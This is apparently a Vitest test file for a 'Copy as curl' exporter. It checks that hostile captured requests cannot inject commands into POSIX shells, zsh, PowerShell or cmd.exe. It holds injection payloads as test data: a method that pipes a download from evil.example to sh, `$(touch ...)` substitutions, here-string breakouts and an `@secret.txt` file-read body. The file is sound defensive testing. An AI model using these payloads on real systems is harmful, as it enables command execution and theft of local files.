// @vitest-environment node
import { spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import type { CaptureDetail } from "@/lib/api/types";
import { METHOD_TOKEN, shellQuote, toCurl } from "./curl";

const base: CaptureDetail = {
  id: "18a2b3c4d5e6f708",
  time: "2026-12-10T10:15:02Z",
  route: "/api",
  method: "GET",
  host: "evil.example",
  path: "/api",
  status: 200,
  duration_ms: 1,
  req_size: 0,
  resp_size: 0,
  req_truncated: false,
  resp_truncated: false,
};

// The reviewer's payload: a method that is a valid token for Go's server but
// would run a pipe in a shell if left unquoted.
const EVIL_METHOD = "X`curl$IFS-s$IFS'evil.example'|sh`";

// Payloads from the final review, all chosen by an anonymous data-plane client.
const AT_BODY = "@secret.txt"; // curl reads a file for a --data-binary value starting with @
const GLOB_QUERY = "id=[1-3]&x={a,b}"; // curl URL globbing: six requests
const PS_PATH = `/a';Write-Output("INJECTED-1337");New-Item -ItemType File PWNED-PS;'`;
const CMD_QUERY = "a=1&echo(CMD-INJECTED&b=2";
// PowerShell also closes single-quoted strings on the typographic quotes.
const SMART = "x\u2019;New-Item -ItemType File PWNED-SMART;\u2018y";
// A body that tries to end a PowerShell here-string and run a line.
const HERE_BODY = "x\n'@\nNew-Item -ItemType File PWNED-HERE\n@'\ny \u00fc \\ \"q\" $(id) `id`";

const hasSh = spawnSync("sh", ["-c", "exit 0"]).status === 0;
const hasCurl = spawnSync("curl", ["--version"]).status === 0;
const hasZsh = spawnSync("zsh", ["-fc", "exit 0"]).status === 0;
const psExe = ["pwsh", "powershell.exe"].find(
  (exe) =>
    spawnSync(exe, ["-NoProfile", "-NonInteractive", "-Command", "Get-Command curl.exe"], {
      encoding: "utf8",
    }).status === 0,
);

/** Runs the command with curl swapped for printf, in an empty directory. */
function runAsPrintf(cmd: string): { out: string; files: string[] } {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "curl-test-"));
  const script = cmd.replace(/^curl /m, "printf '[%s]\\n' ");
  const r = spawnSync("sh", ["-c", script], { cwd: dir, encoding: "utf8" });
  const files = fs.readdirSync(dir);
  fs.rmSync(dir, { recursive: true, force: true });
  return { out: r.stdout, files };
}

type Seen = { method: string; url: string; headers: http.IncomingHttpHeaders; body: string };

/** A loopback HTTP listener that records every request it gets. */
let server: http.Server;
let seen: Seen[] = [];
let origin = "";
beforeAll(async () => {
  server = http.createServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (c: Buffer) => chunks.push(c));
    req.on("end", () => {
      seen.push({
        method: req.method ?? "",
        url: req.url ?? "",
        headers: req.headers,
        body: Buffer.concat(chunks).toString("utf8"),
      });
      res.end("ok");
    });
  });
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});
afterAll(() => new Promise<void>((r) => server.close(() => r())));

/** Runs a script with a shell in a fresh directory holding a secret file. */
async function runIn(
  exe: string,
  args: (dir: string) => string[],
  setup?: (dir: string) => void,
  stdin?: string,
): Promise<{ files: string[]; out: string; requests: Seen[] }> {
  seen = [];
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "curl-run-"));
  fs.writeFileSync(path.join(dir, "secret.txt"), "OPERATOR-LOCAL-SECRET");
  setup?.(dir);
  const before = new Set(fs.readdirSync(dir));
  const out = await new Promise<string>((resolve) => {
    const p = spawn(exe, args(dir), { cwd: dir });
    let text = "";
    p.stdout.on("data", (d: Buffer) => (text += d.toString()));
    p.stderr.on("data", (d: Buffer) => (text += d.toString()));
    p.on("close", () => resolve(text));
    // Fed on standard input, like a paste: bytes arrive as written (a
    // command-line argument would be re-encoded on Windows).
    p.stdin.end(stdin ?? "");
  });
  const files = fs.readdirSync(dir).filter((f) => !before.has(f));
  fs.rmSync(dir, { recursive: true, force: true });
  return { files, out, requests: seen };
}

const evil: CaptureDetail = {
  ...base,
  method: "POST",
  host: "evil$(touch PWNED-HOST).example",
  path: "/a$(touch PWNED)" + PS_PATH,
  query: `q=\`touch PWNED2\`&${GLOB_QUERY}&${CMD_QUERY}`,
  req_header: {
    "X-Evil": ["'; touch PWNED3; '"],
    "X-Smart": [SMART],
    "Content-Type": ["text/plain"],
  },
  req_body: AT_BODY,
};

// The URL the listener must see: the same request, with every character a
// shell or curl could act on percent-encoded.
const evilPath =
  "/a$%28touch%20PWNED%29/a';Write-Output%28%22INJECTED-1337%22%29;New-Item%20-ItemType%20File%20PWNED-PS;'";
const evilQuery = "q=%60touch%20PWNED2%60&id=%5B1-3%5D&x=%7Ba,b%7D&a=1&echo%28CMD-INJECTED&b=2";

describe("Copy as curl quoting", () => {
  it("quotes every value, shell metacharacters included", () => {
    for (const v of ["a b", "$(id)", "`id`", "it's", "a\\nb", "*", "~", "a;b|c&d"]) {
      expect(shellQuote(v)).toMatch(/^'.*'$/s);
    }
    expect(shellQuote("it's")).toBe(`'it'\\''s'`);
  });

  it("accepts only RFC 7230 tokens as methods", () => {
    expect(METHOD_TOKEN.test("PATCH")).toBe(true);
    expect(METHOD_TOKEN.test("GET /x")).toBe(false);
    expect(METHOD_TOKEN.test("A\r\nB")).toBe(false);
    expect(METHOD_TOKEN.test("")).toBe(false);
  });

  it("quotes a token method that carries shell syntax", () => {
    const out = toCurl({ ...base, method: EVIL_METHOD });
    expect(out).toContain(`-X '${EVIL_METHOD.replace(/'/g, `'\\''`)}'`);
  });

  it("leaves out a method that is not a token, as a comment", () => {
    const out = toCurl({ ...base, method: "GET /x\n$(touch PWNED)" });
    expect(out).not.toMatch(/-X/);
    expect(out.split("\n").filter((l) => l.startsWith("#"))[1]).toContain("not a valid HTTP token");
    expect(out).not.toMatch(/^[^#].*touch/m);
  });

  it("targets the configured proxy, not the captured Host", () => {
    const out = toCurl({ ...base, host: "evil.example" }, "http://localhost:8080");
    expect(out).toContain("'http://localhost:8080/api'");
    expect(out).toContain("# captured Host: evil.example");
    expect(out).not.toMatch(/^curl.*evil\.example/m);
  });

  it("says which shell it is for", () => {
    expect(toCurl(base).split("\n")[0]).toBe(
      "# For a POSIX shell: sh, bash, zsh. Not for PowerShell or cmd.exe.",
    );
    expect(toCurl(base, undefined, "powershell").split("\n")[0]).toBe(
      "# For PowerShell, with curl.exe. Not for cmd.exe or a POSIX shell.",
    );
  });

  it("sends a text body with --data-raw, never as a file name", () => {
    const out = toCurl({ ...base, method: "POST", req_body: AT_BODY });
    expect(out).toContain(`--data-raw '${AT_BODY}'`);
    expect(out).not.toContain("--data-binary '");
    expect(out).toMatch(/^curl --globoff /m);
  });

  it("percent-encodes path and query characters outside RFC 3986's allowed set", () => {
    const out = toCurl({
      ...base,
      path: '/a b"<>\\^`{|}[]\u00fc%41#&()!',
      query: 'q=[1-3]&x={a,b}&y="z"&k=a\'b;c$d(e)!*+,=:@/?',
    });
    expect(out).toContain(
      "'http://localhost:8080/a%20b%22%3C%3E%5C%5E%60%7B%7C%7D%5B%5D%C3%BC%41%23%26%28%29%21" +
        "?q=%5B1-3%5D&x=%7Ba,b%7D&y=%22z%22&k=a'\\''b;c$d%28e%29%21*+,=:@/?'",
    );
  });

  it("leaves no cmd.exe metacharacter in the URL but the query's & separators", () => {
    const c = {
      ...base,
      path: "/x&calc()!|^<>%22",
      query: 'a=1&echo(CMD-INJECTED)&b=!x!|y^<z>"',
    };
    for (const shell of ["posix", "powershell"] as const) {
      const out = toCurl(c, undefined, shell);
      const url = /http:\/\/localhost:8080[^'"\s]*/.exec(out)![0];
      const [p, q] = url.split("?");
      expect(p).not.toMatch(/[&()!|^<>"]/);
      expect(q).not.toMatch(/[()!|^<>"]/);
      expect(q).toBe("a=1&echo%28CMD-INJECTED%29&b=%21x%21%7Cy%5E%3Cz%3E%22");
    }
  });

  it("leaves out a header whose name is not a token, as a comment", () => {
    const out = toCurl({ ...base, req_header: { "@secret.txt": ["x"], "X-Ok": ["1"] } });
    expect(out).not.toContain("-H '@");
    expect(out).toContain("-H 'X-Ok: 1'");
    expect(out).toMatch(/^# header names that are not HTTP tokens were left out$/m);
  });

  it("keeps comment lines to plain characters, so zsh without interactivecomments runs nothing", () => {
    for (const shell of ["posix", "powershell"] as const) {
      const out = toCurl(
        { ...evil, method: "GET /x\n$(touch PWNED)", req_header: { "@a$(x)": ["1"] } },
        undefined,
        shell,
      );
      for (const line of out.split("\n").filter((l) => l.startsWith("#"))) {
        expect(line).toMatch(/^# [A-Za-z0-9 ._:,/+-]*$/);
      }
    }
  });

  it("leaves no unquoted shell syntax in the POSIX command", () => {
    const out = toCurl(evil);
    const code = out
      .split("\n")
      .filter((l) => !l.startsWith("#"))
      .join("\n")
      .replace(/'\\''/g, "")
      .replace(/'[^']*'/g, "Q");
    // Outside the quotes: flags, line continuations and nothing else.
    expect(code).toMatch(/^[A-Za-z0-9 \-Q\\\n]*$/);
  });

  it("builds a PowerShell command whose request lines are curl config, inside a literal here-string", () => {
    const out = toCurl(
      {
        ...evil,
        req_body: HERE_BODY,
        req_header: { ...evil.req_header, "X-Split": ["a\r\nX-B: 1"] },
      },
      undefined,
      "powershell",
    );
    const lines = out.split("\n");
    const start = lines.indexOf("& {");
    expect(start).toBeGreaterThan(0);
    expect(lines.slice(0, start).every((l) => l.startsWith("# "))).toBe(true);
    expect(lines.slice(start, start + 4)).toEqual([
      "& {",
      "$OutputEncoding = [System.Text.UTF8Encoding]::new($false)",
      "$cp = $null; try { $cp = [Console]::InputEncoding; [Console]::InputEncoding = $OutputEncoding } catch {}",
      "@'",
    ]);
    expect(lines.slice(-3)).toEqual([
      "'@ | curl.exe --config -",
      "try { if ($cp) { [Console]::InputEncoding = $cp } } catch {}",
      "}",
    ]);
    const config = lines.slice(start + 4, -3);
    // Every line is a known option with a fully escaped value, so no line can
    // end the here-string ('@, or its typographic variants) early.
    for (const l of config) {
      expect(l).toMatch(
        /^(?:(url|request|header|data-raw) = "(?:[^"\\\r\n]|\\[\\"nrt])*"|globoff)$/,
      );
    }
    // The values decode back to the captured request.
    const unq = (l: string) => JSON.parse(l.slice(l.indexOf('"'))) as string;
    expect(config).toContain("globoff");
    expect(unq(config.find((l) => l.startsWith("url = "))!)).toBe(
      `http://localhost:8080${evilPath}?${evilQuery}`,
    );
    expect(unq(config.find((l) => l.startsWith("request = "))!)).toBe("POST");
    expect(unq(config.find((l) => l.startsWith("data-raw = "))!)).toBe(HERE_BODY);
    expect(config.filter((l) => l.startsWith("header = ")).map(unq)).toEqual([
      "X-Evil: '; touch PWNED3; '",
      `X-Smart: ${SMART}`,
      "Content-Type: text/plain",
    ]);
    expect(out).toMatch(/^# header values with line breaks were left out: X-Split$/m);
  });

  it("keeps a binary body as a file the operator writes", () => {
    const c = { ...base, method: "POST", req_body: "AAE=", req_body_encoding: "base64" as const };
    expect(toCurl(c)).toContain("--data-binary @body.bin");
    expect(toCurl(c, undefined, "powershell")).toContain('data-binary = "@body.bin"');
  });

  it.skipIf(!hasSh)("survives a real shell: no command runs, arguments arrive intact", () => {
    const c: CaptureDetail = {
      ...base,
      method: EVIL_METHOD,
      path: "/a$(touch PWNED)",
      query: "q=`touch PWNED2`",
      req_header: { "X-Evil": ["'; touch PWNED3; '"] },
      req_body: "$(touch PWNED4)",
    };
    const { out, files } = runAsPrintf(toCurl(c));
    expect(files).toEqual([]);
    expect(out).toContain(`[${EVIL_METHOD}]`);
    expect(out).toContain("[http://localhost:8080/a$%28touch%20PWNED%29?q=%60touch%20PWNED2%60]");
    expect(out).toContain("[X-Evil: '; touch PWNED3; ']");
    expect(out).toContain("[$(touch PWNED4)]");
  });
});

describe("Copy as curl run for real", () => {
  const expectEvilRequest = (requests: Seen[], body = AT_BODY, utf8Args = true) => {
    // One request: no globbing. The body is the literal text: no file read.
    expect(requests).toHaveLength(1);
    const r = requests[0]!;
    expect(r.method).toBe("POST");
    expect(r.url).toBe(`${evilPath}?${evilQuery}`);
    expect(r.body).toBe(body);
    expect(r.body).not.toContain("OPERATOR-LOCAL-SECRET");
    expect(r.headers["x-evil"]).toBe("'; touch PWNED3; '");
    if (utf8Args) {
      expect(Buffer.from(r.headers["x-smart"] as string, "latin1").toString("utf8")).toBe(SMART);
    }
  };
  // An MSYS shell on Windows hands native programs their arguments in the
  // ANSI code page, so non-ASCII header bytes only survive on other systems.
  const posixUtf8 = process.platform !== "win32";

  it.skipIf(!hasSh || !hasCurl)(
    "sh with curl: a body starting with @ is sent as text, not read from a file",
    async () => {
      const c = { ...base, method: "POST", path: "/orders", req_body: AT_BODY };
      const { requests } = await runIn("sh", () => ["-s"], undefined, toCurl(c, origin));
      expect(requests.map((r) => r.body)).toEqual([AT_BODY]);
    },
    20_000,
  );

  it.skipIf(!hasSh || !hasCurl)(
    "sh with curl: brackets and braces in the query send one request",
    async () => {
      const c = { ...base, path: "/notes", query: GLOB_QUERY };
      const { requests } = await runIn("sh", () => ["-s"], undefined, toCurl(c, origin));
      expect(requests.map((r) => r.url)).toEqual(["/notes?id=%5B1-3%5D&x=%7Ba,b%7D"]);
    },
    20_000,
  );

  it.skipIf(!hasSh || !hasCurl)(
    "sh with curl: no file read, no globbing, no command",
    async () => {
      const cmd = toCurl(evil, origin);
      const { files, out, requests } = await runIn("sh", () => ["-s"], undefined, cmd);
      expect(files, out).toEqual([]);
      expect(out).not.toContain("INJECTED");
      expectEvilRequest(requests, AT_BODY, posixUtf8);
    },
    20_000,
  );

  it.skipIf(!hasZsh || !hasCurl)(
    "interactive zsh without interactivecomments: comments run nothing",
    async () => {
      const cmd = toCurl(evil, origin);
      const { files, out, requests } = await runIn(
        "zsh",
        () => ["-f", "-i", "-o", "NO_INTERACTIVE_COMMENTS", "-s"],
        undefined,
        cmd + "\n",
      );
      expect(files, out).toEqual([]);
      expectEvilRequest(requests, AT_BODY, posixUtf8);
    },
    20_000,
  );

  it.skipIf(!psExe)(
    `PowerShell (${psExe ?? "not installed"}) with curl.exe: no file read, no globbing, no command`,
    async () => {
      const c = { ...evil, req_body: HERE_BODY };
      // A script file stands in for a paste: UTF-8 with a BOM (Windows
      // PowerShell reads a file without one as ANSI) and CRLF line ends.
      const script = "\ufeff" + toCurl(c, origin, "powershell").replace(/\n/g, "\r\n") + "\r\n";
      const { files, out, requests } = await runIn(
        psExe!,
        (dir) => [
          "-NoProfile",
          "-NonInteractive",
          "-ExecutionPolicy",
          "Bypass",
          "-File",
          path.join(dir, "paste.ps1"),
        ],
        (dir) => fs.writeFileSync(path.join(dir, "paste.ps1"), script, "utf8"),
      );
      expect(files, out).toEqual([]);
      expect(out).not.toContain("INJECTED");
      expectEvilRequest(requests, HERE_BODY);
    },
    60_000,
  );

  it.skipIf(process.platform !== "win32" || psExe !== "powershell.exe")(
    "Windows PowerShell 5.1 under a UTF-8 console code page (chcp 65001): no byte order mark reaches curl",
    async () => {
      const c = { ...evil, req_body: HERE_BODY };
      const script = "\ufeff" + toCurl(c, origin, "powershell").replace(/\n/g, "\r\n") + "\r\n";
      const { files, out, requests } = await runIn(
        "cmd.exe",
        (dir) => ["/d", "/c", path.join(dir, "paste.cmd")],
        (dir) => {
          fs.writeFileSync(path.join(dir, "paste.ps1"), script, "utf8");
          fs.writeFileSync(
            path.join(dir, "paste.cmd"),
            "@chcp 65001 >nul\r\n" +
              "@powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File paste.ps1\r\n",
          );
        },
      );
      expect(out).not.toContain("is unknown");
      expect(files, out).toEqual([]);
      expectEvilRequest(requests, HERE_BODY);
    },
    60_000,
  );
});
